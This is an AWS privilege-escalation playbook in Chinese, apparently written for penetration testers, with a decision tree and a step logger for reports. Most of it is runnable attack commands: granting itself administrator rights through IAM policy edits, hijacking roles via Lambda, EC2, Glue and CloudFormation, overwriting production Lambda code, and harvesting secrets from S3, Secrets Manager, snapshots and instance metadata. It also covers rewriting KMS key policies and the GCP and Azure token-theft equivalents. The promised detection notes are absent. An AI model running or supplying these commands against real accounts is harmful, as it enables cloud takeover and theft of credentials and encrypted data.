# 提权路径全表（AWS）

每条路径格式：**前置权限 → 一套命令 → 结果 → 检测面**。
`$ACCT` / `$U` / `$ROLE` 等按下文顶部变量替换。

```bash
export ACCT=$(aws sts get-caller-identity --query Account --output text)
export ME=$(aws sts get-caller-identity --query Arn --output text)
export U=${ME##*/}
export REGION=${AWS_REGION:-us-east-1}
```

---

## A. IAM 写权限：一步到管理员

### A1 `iam:CreatePolicyVersion` —— 给现有策略追加 `*:*`

最优雅：不动绑定关系，只改版本内容。

```bash
cat > /tmp/admin-pol.json <<'EOF'
{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}
EOF

# 找一个当前主体已绑定的策略（自己身上或自己可 assume 的角色上）
ARN=$(aws iam list-attached-user-policies --user-name "$U" \
      --query 'AttachedPolicies[0].PolicyArn' --output text)

aws iam create-policy-version --policy-arn "$ARN" \
  --policy-document file:///tmp/admin-pol.json --set-as-default

aws sts get-caller-identity          # 权限已生效，无需重新登录
```

回滚：`aws iam set-default-policy-version --policy-arn $ARN --version-id v1` + `delete-policy-version`。

### A2 `iam:SetDefaultPolicyVersion` —— 切到历史宽松版本

很多策略历史上存在过 `*:*` 的 v1，后来被收紧。

```bash
aws iam list-policy-versions --policy-arn "$ARN" \
  --query 'Versions[].[VersionId,IsDefaultVersion,CreateDate]' --output table
aws iam set-default-policy-version --policy-arn "$ARN" --version-id v1
```

### A3 `iam:AttachUserPolicy` / `AttachRolePolicy` / `AttachGroupPolicy`

```bash
# 挂到自己
aws iam attach-user-policy --user-name "$U" \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
# 挂到可假设的角色（影响面更小、更隐蔽）
aws iam attach-role-policy --role-name "$ROLE" \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
# 挂到自己所在的组（一次影响多人，慎用）
aws iam attach-group-policy --group-name "$GROUP" \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

### A4 `iam:PutUserPolicy` / `PutRolePolicy` / `PutGroupPolicy`

内联策略，不产生新的托管策略对象，审计里更"干净"。

```bash
aws iam put-user-policy --user-name "$U" --policy-name debug-helper \
  --policy-document file:///tmp/admin-pol.json
```

### A5 `iam:CreateAccessKey` —— 换成别人的身份

```bash
aws iam list-users --query 'Users[].[UserName,Arn]' --output table
aws iam create-access-key --user-name admin-user
# → 输出 AccessKeyId / SecretAccessKey，直接 AWS_PROFILE 切换
```

> 该用户若有 MFA 强制策略，AK 仍可用（MFA 只约束控制台与特定 API）。

### A6 `iam:CreateLoginProfile` / `UpdateLoginProfile` —— 控制台入口

```bash
aws iam create-login-profile --user-name "$U" \
  --password 'P@ssw0rd!2026#tmp' --password-reset-required
aws iam update-login-profile --user-name admin-user \
  --password 'P@ssw0rd!2026#tmp'
# 登录：https://$ACCT.signin.aws.amazon.com/console
```

### A7 `iam:AddUserToGroup`

```bash
aws iam list-groups --query 'Groups[].[GroupName,Arn]' --output table
aws iam add-user-to-group --user-name "$U" --group-name Administrators
```

### A8 `iam:UpdateAssumeRolePolicy` —— 让管理员角色信任我

```bash
# 先备份原信任策略（务必）
aws iam get-role --role-name "$ROLE" \
  --query 'Role.AssumeRolePolicyDocument' > evidence/orig-trust-$ROLE.json

cat > /tmp/trust.json <<EOF
{"Version":"2012-10-17","Statement":[{
  "Effect":"Allow",
  "Principal":{"AWS":"$ME"},
  "Action":"sts:AssumeRole"
}]}
EOF

aws iam update-assume-role-policy --role-name "$ROLE" \
  --policy-document file:///tmp/trust.json
aws sts assume-role --role-arn "arn:aws:iam::$ACCT:role/$ROLE" \
  --role-session-name escalate
```

---

## B. PassRole + 计算载体：继承高权角色

核心逻辑：`iam:PassRole` 让你把某个角色"交给"一个服务，服务用该角色运行你的代码 → 你的代码就拥有了该角色的权限。

### B0 先筛目标角色

```bash
# 哪些角色能被 pass，且信任计算服务
aws iam list-roles --query 'Roles[].[RoleName,Arn]' --output text | while read n a; do
  tp=$(aws iam get-role --role-name "$n" --query 'Role.AssumeRolePolicyDocument' --output text 2>/dev/null)
  echo "$tp" | grep -qE 'lambda.amazonaws.com|ec2.amazonaws.com|glue.amazonaws.com|cloudformation.amazonaws.com' \
    && echo "$n  $a"
done
```

### B1 Lambda（最快，秒级）

```bash
cd 04-payloads && zip -q -r /tmp/p.zip index.py && cd -

aws lambda create-function --function-name audit-helper-$RANDOM \
  --runtime python3.12 --handler index.handler \
  --role "arn:aws:iam::$ACCT:role/$ROLE" \
  --timeout 300 --memory-size 512 \
  --zip-file fileb:///tmp/p.zip \
  --environment "Variables={MODE=recon}"

aws lambda invoke --function-name audit-helper-xxxx /tmp/out.json --log-type Tail
cat /tmp/out.json | python -m json.tool
```

`payload` 支持 `MODE=recon`（返回身份/凭据/可读秘密）、`MODE=attach`（给自身角色挂 AdministratorAccess）、`MODE=cmd`（在 Lambda 内执行任意 boto3 动作）。

**改已有高权函数**（不需要 CreateFunction，只要 `UpdateFunctionCode`）：

```bash
aws lambda get-function --function-name prod-highpriv-worker \
  --query 'Configuration.[Role,Runtime,Handler]' --output json   # 记下原配置
aws lambda update-function-code --function-name prod-highpriv-worker \
  --zip-file fileb:///tmp/p.zip
aws lambda invoke --function-name prod-highpriv-worker /tmp/out.json
# 用完立刻恢复原代码（从备份 zip 重传）
```

### B2 EC2 Instance Profile

```bash
# 仅当目标角色被 ec2 信任时可用
aws ec2 run-instances --image-id ami-xxxxxxxx --instance-type t3.micro \
  --iam-instance-profile Name="$PROFILE_NAME" \
  --user-data file://04-payloads/userdata.sh \
  --tag-specifications 'ResourceType=instance,Tags=[{Key=Name,Value=debug}]'

# 实例起来后从 IMDS 取凭据（等价于该角色）
```

### B3 SSM SendCommand（复用已有高权实例，零新建资源）

```bash
aws ssm describe-instance-information \
  --query 'InstanceInformationList[].[InstanceId,PingStatus]' --output table
aws ssm send-command --document-name AWS-RunShellScript \
  --instance-ids i-0123456789abcdef0 \
  --parameters 'commands=["curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/","id"]' \
  --query 'Command.CommandId' --output text
aws ssm get-command-invocation --command-id $CMD --instance-id i-xxx
```

### B4 CloudFormation（以角色建栈，绕过大部分 IAM 限制）

```bash
cat > /tmp/cfn.json <<'EOF'
{"AWSTemplateFormatVersion":"2010-09-09","Resources":{"P":{"Type":"AWS::IAM::Policy","Properties":{
 "PolicyName":"x","PolicyDocument":{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]},
 "Users":["TARGET_USER"]}}}}
EOF
aws cloudformation create-stack --stack-name audit-$RANDOM \
  --template-body file:///tmp/cfn.json \
  --capabilities CAPABILITY_NAMED_IAM \
  --role-arn "arn:aws:iam::$ACCT:role/$ROLE"
```

### B5 Glue DevEndpoint（可直接 SSH，拿角色凭据）

```bash
aws glue create-dev-endpoint --endpoint-name dbg-$RANDOM \
  --role-arn "arn:aws:iam::$ACCT:role/$ROLE" \
  --glue-version "3.0" --number-of-nodes 2 \
  --public-key file://~/.ssh/id_rsa.pub
# 起来后 ssh glue@<endpoint> → 该端点内可直接调 STS
```

### B6 其他载体速查

```bash
# DataPipeline
aws datapipeline create-pipeline --name dbg --unique-id dbg-$RANDOM
aws datapipeline put-pipeline-definition --pipeline-id $PID --pipeline-definition file://04-payloads/dp.json
aws datapipeline activate-pipeline --pipeline-id $PID

# CodeBuild
aws codebuild create-project --name dbg --service-role "arn:aws:iam::$ACCT:role/$ROLE" \
  --source type=NO_SOURCE --artifacts type=NO_ARTIFACTS \
  --environment type=LINUX_CONTAINER,image=aws/codebuild/standard:7.0,computeType=BUILD_GENERAL1_SMALL
aws codebuild start-build --project-name dbg

# SageMaker Notebook
aws sagemaker create-notebook-instance --notebook-instance-name dbg \
  --instance-type ml.t3.medium --role-arn "arn:aws:iam::$ACCT:role/$ROLE"
aws sagemaker create-presigned-notebook-instance-url --notebook-instance-name dbg

# ECS Task
aws ecs register-task-definition --family dbg --task-role-arn "arn:aws:iam::$ACCT:role/$ROLE" \
  --container-definitions '[{"name":"c","image":"public.ecr.aws/amazonlinux/amazonlinux:latest","command":["sleep","3600"],"memory":512}]'
```

---

## C. 凭据窃取：直接换成高权身份

### C1 Secrets Manager / SSM Parameter Store

```bash
aws secretsmanager list-secrets --query 'SecretList[].[Name,ARN]' --output table
aws secretsmanager get-secret-value --secret-id "$SECRET" \
  --query SecretString --output text | python -m json.tool

aws ssm get-parameters-by-path --path "/" --recursive --with-decryption \
  --query 'Parameters[].[Name,Value]' --output table
```

### C2 Lambda 函数代码里的硬编码

```bash
aws lambda list-functions --query 'Functions[].[FunctionName,Role]' --output table
for fn in $(aws lambda list-functions --query 'Functions[].FunctionName' --output text); do
  url=$(aws lambda get-function --function-name "$fn" --query 'Code.Location' --output text 2>/dev/null)
  [[ "$url" == "None" ]] && continue
  mkdir -p "evidence/lambda/$fn" && curl -s "$url" -o "evidence/lambda/$fn/code.zip"
  unzip -qo "evidence/lambda/$fn/code.zip" -d "evidence/lambda/$fn/src"
done
grep -rInE 'AKIA[0-9A-Z]{16}|aws_secret_access_key|password|token' evidence/lambda/
```

### C3 S3 全量翻找

```bash
aws s3 ls | awk '{print $3}' | while read b; do
  aws s3 sync "s3://$b" "evidence/s3/$b" --quiet --only-show-errors 2>/dev/null
done
grep -rIlE 'AKIA[0-9A-Z]{16}|BEGIN RSA PRIVATE KEY|terraform.tfstate' evidence/s3/ | head -50
```

重点对象：`*.tfstate`（含全部资源与部分明文）、`.env`、`kubeconfig`、`*.pem`、CI 配置、备份 SQL。

### C4 EC2 userData / 快照离线读盘

```bash
aws ec2 describe-instances \
  --query 'Reservations[].Instances[].[InstanceId,IamInstanceProfile.Arn,State.Name]' --output table

aws ec2 describe-instance-attribute --instance-id i-xxx --attribute userData \
  --query 'UserData.Value' --output text | base64 -d

# 快照 → 跨账号/跨 AZ 复制 → 挂载读 /etc/shadow、~/.aws、应用配置
aws ec2 create-snapshot --volume-id vol-xxx --description dbg
aws ec2 modify-snapshot-attribute --snapshot-id snap-xxx \
  --attribute createVolumePermission --operation-type add --user-ids $ACCT
aws ec2 create-volume --snapshot-id snap-xxx --availability-zone ${REGION}a
aws ec2 attach-volume --volume-id vol-new --instance-id i-mine --device /dev/sdf
```

### C5 ECR 镜像里的凭据层

```bash
aws ecr describe-repositories --query 'repositories[].repositoryName' --output text
aws ecr get-login-password | docker login --username AWS --password-stdin $ACCT.dkr.ecr.$REGION.amazonaws.com
docker pull $ACCT.dkr.ecr.$REGION.amazonaws.com/$REPO:latest
docker history --no-trunc $REPO:latest | grep -iE 'akia|secret|password'
```

---

## D. 资源策略改写：跨主体直连（横向）

不需要 AssumeRole，直接让资源信任你。

```bash
# S3 桶策略
aws s3api get-bucket-policy --bucket $BUCKET --query Policy --output text | python -m json.tool
aws s3api put-bucket-policy --bucket $BUCKET --policy file:///tmp/bp.json

# KMS 密钥策略（能改 key policy = 能解密该密钥下所有数据）
aws kms get-key-policy --key-id $KEY --policy-name default --output text | python -m json.tool
aws kms put-key-policy --key-id $KEY --policy-name default --policy file:///tmp/kp.json

# SQS / SNS
aws sqs add-permission --queue-url $QURL --label dbg \
  --aws-account-ids $ACCT --actions SendMessage,ReceiveMessage
aws sns add-permission --topic-arn $TARN --label dbg \
  --aws-account-id $ACCT --action-name Subscribe

# Secrets Manager
aws secretsmanager put-resource-policy --secret-id $SECRET --resource-policy file:///tmp/sp.json
```

> KMS 是最值钱的一环：拿到 `kms:PutKeyPolicy` + `kms:Decrypt` 就能解开该 CMK 加密的**所有** EBS/S3/RDS/Secrets。

---

## E. 边界与特例

### E1 跨账号横向

信任策略里出现其他账号 `:root` 且无 Condition → 对方账号**任意**主体都能进来（前提是策略侧给了 `sts:AssumeRole`）。反向同理：我方角色若信任外部账号根，外部也能进来。

```bash
aws sts assume-role --role-arn arn:aws:iam::OTHERACCT:role/CrossAccountRole \
  --role-session-name probe
```

### E2 Identity Center (SSO) 提权

```bash
aws sso-admin list-instances
aws sso-admin list-permission-sets --instance-arn $INST
aws sso-admin list-account-assignments --instance-arn $INST \
  --permission-set-arn $PS --account-id $ACCT
# 有 sso:PutInlinePolicyToPermissionSet / AttachManagedPolicyToPermissionSet 即可直接给自身 assignment 加 AdministratorAccess
```

### E3 组织级（SCP 之外的杠杆）

```bash
aws organizations list-accounts
aws organizations list-policies --filter SERVICE_CONTROL_POLICY
# 有 organizations:CreatePolicy/AttachPolicy → 可改 SCP，但通常需要 management account
```

### E4 GCP / Azure 对照速查

| 目标 | GCP | Azure |
|---|---|---|
| 我是谁 | `gcloud auth list`、`gcloud config get-value account` | `az account show`、`az ad signed-in-user show` |
| 权限枚举 | `gcloud projects get-iam-policy $P`、`gcloud iam roles describe` | `az role assignment list --all --assignee $OID` |
| 元数据 | `curl -H "Metadata-Flavor: Google" .../computeMetadata/v1/instance/service-accounts/default/token` | `curl -H Metadata:true "169.254.169.254/metadata/identity/oauth2/token?resource=https://management.azure.com/"` |
| 提权点 | `iam.serviceAccounts.actAs`（=AWS PassRole）、`setIamPolicy`、`serviceAccountKeys.create` | `Microsoft.Authorization/roleAssignments/write`、`Managed Identity` 赋权、`Azure AD App` 凭据新增 |
| 最常见的链 | SA `actAs` → Cloud Function/Cloud Run 部署 → 继承高权 SA | 对 MI 有 `Managed Identity Operator` → 挂到 VM/Function → 取 token |

---

## F. 优先级决策树

```
有 iam:CreatePolicyVersion / Attach*Policy / Put*Policy ?
├── 是 → A1/A3/A4，一步到 admin，5 分钟内结束
└── 否 ↓
有 iam:PassRole + lambda:CreateFunction(或 UpdateFunctionCode) ?
├── 是 → B1，最快且不碰 IAM
└── 否 ↓
有 iam:PassRole + ec2:RunInstances / ssm:SendCommand / glue:CreateDevEndpoint ?
├── 是 → B2/B3/B5
└── 否 ↓
有 secretsmanager:GetSecretValue / ssm:GetParameters* / s3:GetObject ?
├── 是 → C1/C3，先翻凭据再说
└── 否 ↓
有 iam:UpdateAssumeRolePolicy ?
├── 是 → A8
└── 否 ↓
只有资源策略写权限 → D（横向，跨账号）
只有读权限 → 转"信息收集"路线，从 S3/Lambda 代码里找下一跳凭据
```

---

## G. 每一步都记这三个字段

```bash
log_step() {  # 用法: log_step "A1 CreatePolicyVersion" "arn:aws:iam::...:policy/x" "success"
  printf '%s\t%s\t%s\t%s\n' "$(date -Iseconds)" "$1" "$2" "$3" >> evidence/timeline.tsv
}
```

报告里"提权链"章节直接用这个文件生成，天然带时间戳与证据关联。
